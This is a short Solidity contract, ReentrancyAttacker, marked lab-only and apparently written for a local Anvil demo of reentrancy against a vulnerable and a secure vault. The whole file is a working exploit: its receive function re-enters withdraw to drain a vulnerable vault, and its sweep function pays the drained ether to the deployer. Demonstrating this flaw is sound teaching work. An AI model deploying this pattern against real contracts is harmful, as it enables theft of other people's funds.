// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

interface IEtherVault {
    function deposit() external payable;
    function withdraw() external;
}

/// @title ReentrancyAttacker
/// @notice LAB ONLY. Exploit helper used by the Anvil demo script. It works
///         against both VulnerableVault (drains it) and SecureVault (reverts).
contract ReentrancyAttacker {
    IEtherVault public immutable vault;
    address public immutable owner;

    constructor(IEtherVault _vault) {
        vault = _vault;
        owner = msg.sender;
    }

    function attack() external payable {
        vault.deposit{value: msg.value}();
        vault.withdraw();
    }

    receive() external payable {
        if (address(vault).balance >= msg.value) {
            vault.withdraw();
        }
    }

    function sweep() external {
        require(msg.sender == owner, "not owner");
        (bool ok,) = owner.call{value: address(this).balance}("");
        require(ok, "sweep failed");
    }
}
